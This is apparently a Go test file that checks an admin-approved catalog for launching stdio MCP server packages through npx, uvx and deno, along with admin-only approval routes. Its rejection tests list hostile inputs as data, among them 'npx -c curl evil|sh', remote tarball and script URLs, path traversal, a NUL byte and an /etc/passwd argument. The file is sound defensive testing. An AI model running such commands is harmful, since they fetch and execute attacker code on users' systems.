package mcpbridge

import (
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/agenttale/shared/pkg/database"
	"github.com/agenttale/shared/pkg/models"
	"github.com/gin-gonic/gin"
)

// seedStdioPackage inserts an approved catalog row whose canonical argv is the
// default one for its command. Idempotent per (command, package, version).
func seedStdioPackage(_ *testing.T, command, pkg, version string, allowArgs bool, pattern string) *models.StdioPackage {
	canon, _ := json.Marshal(defaultCanonicalArgs(command, pkg, version))
	row := models.StdioPackage{
		Command: command, Package: pkg, Version: version,
		CanonicalArgs: string(canon), AllowUserArgs: allowArgs, ArgPattern: pattern,
		Status: models.StdioPackageApproved, ApprovedBy: "0xadmin",
	}
	database.DB.Where(models.StdioPackage{Command: command, Package: pkg, Version: version}).FirstOrCreate(&row)
	return &row
}

func TestParseStdioInvocation_RejectsCodeExecutionVectors(t *testing.T) {
	bad := []struct {
		name    string
		command string
		args    []string
	}{
		{"node is not a catalog command", "node", []string{"-e", "process.exit()"}},
		{"python -c", "python3", []string{"-c", "import os"}},
		{"npx -c", "npx", []string{"-c", "curl evil|sh"}},
		{"npx --call", "npx", []string{"--call", "x"}},
		{"npx -p", "npx", []string{"-p", "evil", "good@1.0.0"}},
		{"npx --package", "npx", []string{"--package=evil", "good@1.0.0"}},
		{"npx local path", "npx", []string{"./evil.js"}},
		{"npx file spec", "npx", []string{"file:../evil"}},
		{"npx git spec", "npx", []string{"git+https://github.com/x/y"}},
		{"npx url spec", "npx", []string{"https://evil.example/x.tgz"}},
		{"npx range version", "npx", []string{"pkg@^1.0.0"}},
		{"npx dist-tag", "npx", []string{"pkg@beta"}},
		{"npx traversal", "npx", []string{"../x@1.0.0"}},
		{"npx no package", "npx", []string{"-y"}},
		{"uvx --from", "uvx", []string{"--from", "evil", "tool"}},
		{"uvx url", "uvx", []string{"git+https://x/y"}},
		{"deno without run", "deno", []string{"eval", "1"}},
		{"deno url", "deno", []string{"run", "https://evil/x.ts"}},
		{"deno local file", "deno", []string{"run", "./x.ts"}},
		{"deno unknown flag", "deno", []string{"run", "--unstable-ffi", "npm:p@1.0.0"}},
		{"nul byte", "npx", []string{"pkg@1.0.0\x00"}},
	}
	for _, tc := range bad {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := parseStdioInvocation(tc.command, tc.args); err == nil {
				t.Fatalf("parseStdioInvocation(%q, %q) accepted; want rejection", tc.command, tc.args)
			}
		})
	}
}

func TestParseStdioInvocation_AcceptsPlainPackages(t *testing.T) {
	cases := []struct {
		command  string
		args     []string
		pkg, ver string
		user     int
	}{
		{"npx", []string{"-y", "@modelcontextprotocol/server-github"}, "@modelcontextprotocol/server-github", "", 0},
		{"npx", []string{"-y", "@scope/pkg@1.2.3", "/data"}, "@scope/pkg", "1.2.3", 1},
		{"npx", []string{"pkg@latest"}, "pkg", "", 0},
		{"uvx", []string{"mcp-server-git==0.6.2"}, "mcp-server-git", "0.6.2", 0},
		{"uvx", []string{"mcp-server-git@0.6.2", "--repository", "/r"}, "mcp-server-git", "0.6.2", 2},
		{"deno", []string{"run", "-A", "npm:@x/y@2.0.0"}, "npm:@x/y", "2.0.0", 0},
		{"deno", []string{"run", "--allow-net=api.x.com", "jsr:@std/cli@1.0.0"}, "jsr:@std/cli", "1.0.0", 0},
	}
	for _, tc := range cases {
		id, err := parseStdioInvocation(tc.command, tc.args)
		if err != nil {
			t.Fatalf("%s %v: %v", tc.command, tc.args, err)
		}
		if id.pkg != tc.pkg || id.version != tc.ver || len(id.userArgs) != tc.user {
			t.Fatalf("%s %v: got pkg=%q ver=%q user=%v", tc.command, tc.args, id.pkg, id.version, id.userArgs)
		}
	}
}

func TestResolveStdio_CatalogDecides(t *testing.T) {
	svc, _ := newStdioTestService(t)
	seedStdioPackage(t, "npx", "good-mcp", "1.2.3", true, `/data/\w+`)
	seedStdioPackage(t, "npx", "good-mcp", "1.3.0", false, "")

	// Unpinned and @latest resolve to the newest approved version, rewritten.
	for _, args := range [][]string{{"-y", "good-mcp"}, {"good-mcp@latest"}} {
		r := svc.ResolveStdio("npx", args)
		if r.Status != StdioResolveApproved || !r.Rewritten || !r.Unpinned {
			t.Fatalf("%v: %+v", args, r)
		}
		if !strings.HasPrefix(r.Args[len(r.Args)-1], "good-mcp@1.") {
			t.Fatalf("%v resolved to %v", args, r.Args)
		}
	}

	// Exact version: runs the CATALOG argv, not the user's flags.
	r := svc.ResolveStdio("npx", []string{"-q", "good-mcp@1.2.3", "/data/abc"})
	if r.Status != StdioResolveApproved {
		t.Fatalf("approved version rejected: %+v", r)
	}
	if got := strings.Join(r.Args, " "); got != "-y good-mcp@1.2.3 /data/abc" {
		t.Fatalf("argv = %q", got)
	}

	// Args outside the approved pattern, or on a package that takes none.
	if r := svc.ResolveStdio("npx", []string{"good-mcp@1.2.3", "/etc/passwd"}); r.Status != StdioResolveUnsupported {
		t.Fatalf("pattern violation accepted: %+v", r)
	}
	if r := svc.ResolveStdio("npx", []string{"good-mcp@1.3.0", "x"}); r.Status != StdioResolveUnsupported {
		t.Fatalf("extra args on a no-args package accepted: %+v", r)
	}

	// A version the admin never approved is pending, with a hint.
	r = svc.ResolveStdio("npx", []string{"good-mcp@9.9.9"})
	if r.Status != StdioResolvePending || r.Hint == "" {
		t.Fatalf("unknown version: %+v", r)
	}

	// An unknown package, and an unpinned unknown package.
	if r := svc.ResolveStdio("npx", []string{"evil@1.0.0"}); r.Status != StdioResolvePending || len(r.Args) != 0 {
		t.Fatalf("unknown package must never carry an argv: %+v", r)
	}
	if r := svc.ResolveStdio("npx", []string{"evil"}); r.Status != StdioResolvePending || len(r.Args) != 0 {
		t.Fatalf("unpinned unknown package: %+v", r)
	}
	if r := svc.ResolveStdio("node", []string{"x.js"}); r.Status != StdioResolveUnsupported {
		t.Fatalf("node accepted: %+v", r)
	}
}

func TestImportFromStdio_RefusesUnapprovedAndNeverReachesRunner(t *testing.T) {
	svc, runner := newStdioTestService(t)
	_, err := svc.ImportFromStdio(context.Background(), "0xowner", "Evil", "",
		"npx", []string{"-y", "evil-pkg@1.0.0"}, nil, nil)
	if !errors.Is(err, ErrStdioNotApproved) {
		t.Fatalf("err = %v, want ErrStdioNotApproved", err)
	}
	if runner.lastCommand != "" {
		t.Fatalf("an unapproved package reached the runner: %q %v", runner.lastCommand, runner.lastArgs)
	}
	if statusFor(err) != http.StatusForbidden {
		t.Fatalf("statusFor = %d, want 403", statusFor(err))
	}
}

func TestExecutor_LegacyAndRevokedStdioRowsAreRefusedWithoutCharge(t *testing.T) {
	svc, runner := newStdioTestService(t)
	ts, err := clickupImport(svc)
	if err != nil {
		t.Fatalf("import: %v", err)
	}
	_, defs, _ := svc.GetBySlug(ts.Slug)
	exec := NewExecutor(svc, nil)

	// Revoke: the package is rejected after the toolset was created.
	database.DB.Model(&models.StdioPackage{}).Where("package = ?", "mcp-remote").
		Update("status", models.StdioPackageRejected)
	runner.lastCommand = ""
	_, _, err = exec.callStdioMCP(context.Background(), ts, &defs[0], nil)
	if !errors.Is(err, ErrStdioNotApproved) {
		t.Fatalf("revoked package still callable: err=%v", err)
	}
	if runner.lastCommand != "" {
		t.Fatal("revoked package reached the runner")
	}

	// Re-approve: the very same row works again with no migration step.
	database.DB.Model(&models.StdioPackage{}).Where("package = ?", "mcp-remote").
		Update("status", models.StdioPackageApproved)
	if _, st, err := exec.callStdioMCP(context.Background(), ts, &defs[0], nil); err != nil || st != 200 {
		t.Fatalf("after re-approval: status=%d err=%v", st, err)
	}

	// A row created before the catalog existed: raw user argv, no catalog entry.
	legacyPayload, _ := svc.encodeStdioPayload([]string{"-y", "never-approved"}, nil)
	legacy := *ts
	legacy.StdioPayloadEnc = legacyPayload
	if _, _, err := exec.callStdioMCP(context.Background(), &legacy, &defs[0], nil); !errors.Is(err, ErrStdioNotApproved) {
		t.Fatalf("legacy row ran: err=%v", err)
	}
}

func TestStdioSessionKeysAreWalletScoped(t *testing.T) {
	svc, runner := newStdioTestService(t)
	seedStdioPackage(t, "npx", "mcp-remote", "0.1.0", true, `https://\S+`)
	args := []string{"-y", "mcp-remote@0.1.0", "https://x.example/mcp"}

	var keys []string
	for _, w := range []string{"0xa", "0xb"} {
		if _, err := svc.ImportFromStdio(context.Background(), w, "Same Name", "", "npx", args, nil, nil); err != nil {
			t.Fatalf("%s: %v", w, err)
		}
	}
	keys = append(keys, runner.dropped...)
	if len(keys) != 2 || keys[0] == keys[1] {
		t.Fatalf("two wallets importing the same name shared a sandbox key: %v", keys)
	}
}

func TestStdioCatalogRoutes_AdminOnlyAndRequestFlow(t *testing.T) {
	svc, _ := newStdioTestService(t)
	gin.SetMode(gin.TestMode)
	h := &Handler{svc: svc}
	wallet := "0xuser"
	isAdmin := func(w string) bool { return w == "0xadmin" }

	r := gin.New()
	as := func(w string) gin.HandlerFunc { return func(c *gin.Context) { c.Set("wallet", w); c.Next() } }
	grp := r.Group("/t")
	grp.POST("/stdio/requests", as(wallet), h.RequestStdioPackage)
	grp.POST("/stdio/resolve", as(wallet), h.ResolveStdioEntries)
	grp.GET("/capabilities", as(wallet), h.StdioCapabilities)
	admin := func(c *gin.Context) {
		if !isAdmin(c.GetString("wallet")) {
			c.AbortWithStatus(http.StatusForbidden)
		}
	}
	grp.POST("/stdio/catalog/:id/approve", as("0xadmin"), admin, h.DecideStdioPackage(true))
	grp.POST("/as-user/catalog/:id/approve", as(wallet), admin, h.DecideStdioPackage(true))

	do := func(method, path, body string) *httptest.ResponseRecorder {
		w := httptest.NewRecorder()
		req := httptest.NewRequest(method, path, strings.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		r.ServeHTTP(w, req)
		return w
	}

	if w := do("GET", "/t/capabilities", ""); w.Code != 200 || !strings.Contains(w.Body.String(), `"stdio_enabled":true`) {
		t.Fatalf("capabilities: %d %s", w.Code, w.Body)
	}
	// Request → pending row; a duplicate request collapses into the same row.
	body := `{"command":"npx","args":["-y","new-pkg@2.0.0"],"note":"please"}`
	w1 := do("POST", "/t/stdio/requests", body)
	w2 := do("POST", "/t/stdio/requests", body)
	if w1.Code != http.StatusAccepted || w2.Code != http.StatusAccepted {
		t.Fatalf("request: %d / %d %s", w1.Code, w2.Code, w1.Body)
	}
	var n int64
	database.DB.Model(&models.StdioPackage{}).Where("package = ?", "new-pkg").Count(&n)
	if n != 1 {
		t.Fatalf("duplicate requests created %d rows", n)
	}
	// An unpinned request is refused.
	if w := do("POST", "/t/stdio/requests", `{"command":"npx","args":["new-pkg"]}`); w.Code != http.StatusBadRequest {
		t.Fatalf("unpinned request = %d", w.Code)
	}

	// Pending until an admin approves.
	res := func() string {
		w := do("POST", "/t/stdio/resolve", `{"entries":[{"key":"k","command":"npx","args":["-y","new-pkg@2.0.0"]}]}`)
		return w.Body.String()
	}
	if !strings.Contains(res(), `"status":"pending"`) {
		t.Fatalf("expected pending: %s", res())
	}
	var row models.StdioPackage
	database.DB.Where("package = ?", "new-pkg").First(&row)
	id := itoa(row.ID)
	if w := do("POST", "/t/as-user/catalog/"+id+"/approve", `{}`); w.Code != http.StatusForbidden {
		t.Fatalf("non-admin approve = %d", w.Code)
	}
	if w := do("POST", "/t/stdio/catalog/"+id+"/approve", `{"canonical_args":["-y","evil@1.0.0"]}`); w.Code == 200 {
		t.Fatal("approval accepted an edited argv that names a different package")
	}
	if w := do("POST", "/t/stdio/catalog/"+id+"/approve", `{"canonical_args":["-y","new-pkg@2.0.0"]}`); w.Code != 200 {
		t.Fatalf("admin approve = %d %s", w.Code, w.Body)
	}
	if !strings.Contains(res(), `"status":"approved"`) {
		t.Fatalf("expected approved: %s", res())
	}
}

func itoa(u uint) string {
	b, _ := json.Marshal(u)
	return string(b)
}

// A toolset whose kind the executor does not know must be refused, not quietly
// treated as an OpenAPI REST toolset (the old fall-through).
func TestExecutor_UnknownKindIsRefusedNotTreatedAsOpenAPI(t *testing.T) {
	svc, _ := newTestService(t)
	var hits int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&hits, 1)
		_, _ = w.Write([]byte(`ok`))
	}))
	defer upstream.Close()

	ts, defs := importTestToolSet(t, svc, upstream.URL)
	ts.Kind = "mystery"
	res, err := callAsOwner(t, svc, ts, defs, "createItem", map[string]any{"body": map[string]any{"name": "x"}})
	if err != nil || res == nil || !res.IsError {
		t.Fatalf("unknown kind must be an error result: res=%+v err=%v", res, err)
	}
	if !strings.Contains(res.Content[0].Text, "unsupported toolset kind") {
		t.Errorf("error should say why, got %q", res.Content[0].Text)
	}
	if got := atomic.LoadInt32(&hits); got != 0 {
		t.Errorf("upstream hit %d times for an unknown kind, want 0", got)
	}
}
